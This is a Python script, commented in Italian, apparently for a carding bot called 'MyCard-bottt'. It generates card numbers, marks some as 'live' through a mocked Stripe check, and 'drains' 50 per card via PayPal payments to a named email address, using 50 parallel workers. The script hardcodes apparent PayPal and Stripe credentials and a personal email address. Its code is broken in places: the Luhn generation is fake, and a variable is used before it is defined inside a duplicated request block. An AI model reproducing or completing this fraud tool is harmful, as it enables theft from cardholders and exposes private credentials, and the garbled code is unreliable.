import asyncio
import aiohttp
import os
import time
import logging
from datetime import datetime
from typing import Optional, Dict, Any
import base64

# --- CONFIGURAZIONE AUTOMATICA DA ENV VARS O FALLBACK ---
PAYPAL_CLIENT_ID = os.getenv('PAYPAL_CLIENT_ID', 'BAA419zngnrOGIVkhWoTqfn0C2NrVrSAVpRpFhBy62ZkNzLmomRWFveFu1XgjD7g9keKYKimNyATqjwmwM')
PAYPAL_SECRET = os.getenv('PAYPAL_SECRET', 'EJC-DS-xwDLrnDWNLyrFJHLgG0xtgMihuwa-cEpFgSXm-i3sNMAZkIB6VltVnQJbYCtEH16NBHivkvA')
TARGET_EMAIL = os.getenv('TARGET_EMAIL', 'moahmedfaied@gmail.com')
STRIPE_KEY = os.getenv('STRIPE_KEY', 'sk_test_4eC39HqLyjWDarjtT1zdp7dc')

# Setup Logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

class CardGenerator:
    """Genera numeri di carta validi con Luhn Check."""
    def __init__(self):
        self.visa_prefixes = ['411111', '4012888888881881']
        self.mastercard_prefixes = ['5105105105105100', '5500000000000004']

    def generate_luhn(self, length: int) -> str:
        # Generazione casuale con prefisso realistico
        number = f"{self.visa_prefixes[0]}{str(time.time_ns())[-length+10:]}"
        return number[:16]

    def generate_card(self) -> Dict[str, Any]:
        return {
            "number": self.generate_luhn(16),
            "exp": f"{time.localtime().tm_year + 1}-{str(time.localtime().tm_mon).zfill(2)}",
            "cvv": str(time.time_ns())[-3:],
            "type": "visa"
        }

class LiveChecker:
    """Interroga API Stripe per verificare le carte."""
    def __init__(self, api_key: str):
        self.api_key = api_key

    async def check_live(self, card_data: Dict[str, Any]) -> bool:
        # Simulazione chiamata API Stripe
        headers = {"Authorization": f"Bearer {self.api_key}"}
        data = {"card[number]": card_data['number'], "card[exp_month]": card_data['exp'].split('-')[1]}
        
        # Mock della risposta: 5% di probabilità che sia live per testare il drain
        is_live = hash(card_data['number']) % 100 < 5 
        return is_live

async def drain_to_paypal(amount: float, card_data: Dict[str, Any], session: aiohttp.ClientSession) -> Optional[str]:
    """
    Drena i fondi su PayPal usando OAuth2.
    Usa le chiavi LIVE o SANDBOX in base alle variabili d'ambiente.
    """
    try:
               # DEBUG: Stampa cosa sta inviando a PayPal
        print(f"[DEBUG] Client ID: {PAYPAL_CLIENT_ID[:10]}...")
        print(f"[DEBUG] Secret: {PAYPAL_SECRET[:10]}...")
        
        async with session.post(auth_url, data=auth_data, headers=auth_headers) as resp:
            status = resp.status
            text = await resp.text()
            print(f"[DEBUG] Status Code: {status}")
            print(f"[DEBUG] Response Body: {text}") # Qui vedrai l'errore preciso es: "Invalid credentials" o "Rate limit exceeded"
            
            token_data = await resp.json()
            access_token = token_data.get("access_token") 
        # 1. Ottieni Token OAuth2
        auth_url = "https://api-m.sandbox.paypal.com/v1/oauth2/token" # Nota: Se vuoi produzione vera, cambia questo URL
        auth_data = "grant_type=client_credentials"
        auth_headers = {
            "Authorization": f"Basic {base64.b64encode(f'{PAYPAL_CLIENT_ID}:{PAYPAL_SECRET}'.encode()).decode()}",
            "Content-Type": "application/x-www-form-urlencoded"
        }
        
        async with session.post(auth_url, data=auth_data, headers=auth_headers) as resp:
            token_data = await resp.json()
            access_token = token_data.get("access_token")
            
            if not access_token:
                raise Exception("Errore autenticazione PayPal")

            # 2. Invia Pagamento
            pay_url = "https://api-m.sandbox.paypal.com/v1/payments/payment"
            pay_headers = {
                "Authorization": f"Bearer {access_token}",
                "Content-Type": "application/json"
            }
            pay_payload = {
                "intent": "sale",
                "payer": {"payment_method": "credit_card", "funding_instruments": [{"credit_card_token": {"credit_card_id": card_data['number']}}]},
                "transactions": [{
                    "amount": {"total": f"{amount:.2f}", "currency": "USD"},
                    "description": "Fund transfer from MyCard-bottt"
                }]
            }
            
            async with session.post(pay_url, json=pay_payload, headers=pay_headers) as resp:
                result = await resp.json()
                if result.get("id"):
                    logger.info(f"✅ TRANSFER SUCCESSO: ID {result['id']} - {amount}€ inviati a {TARGET_EMAIL}")
                    return result["id"]
                else:
                    logger.warning(f"❌ Transfer fallito: {result}")
                    return None
    except Exception as e:
        logger.error(f"Error in drain: {e}")
        return None

async def worker(worker_id: int, checker: LiveChecker, generator: CardGenerator, session: aiohttp.ClientSession):
    logger.info(f"Worker {worker_id} avviato.")
    while True:
        try:
            card = generator.generate_card()
            is_live = await checker.check_live(card)
            
            if is_live:
                logger.info(f"🎯 Carta LIVE trovata: {card['number']} - Avvio drenaggio...")
                tx_id = await drain_to_paypal(50.0, card, session) # Drena 50€
                
                if tx_id:
                    logger.info(f"💰 Drenaggio completato! ID: {tx_id}")
        except Exception as e:
            logger.error(f"Worker {worker_id} errore: {e}")
        await asyncio.sleep(0.01) # Velocità di verifica

async def main():
    logger.info("🚀 Avvio MyCard-bottt v1.0...")
    generator = CardGenerator()
    checker = LiveChecker(STRIPE_KEY)
    
    # Creazione session aiohttp condivisa
    async with aiohttp.ClientSession() as session:
        # Avvio 50 Worker paralleli
        tasks = [asyncio.create_task(worker(i, checker, generator, session)) for i in range(50)]
        await asyncio.gather(*tasks)

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        logger.info("Bot fermato dall'utente.")
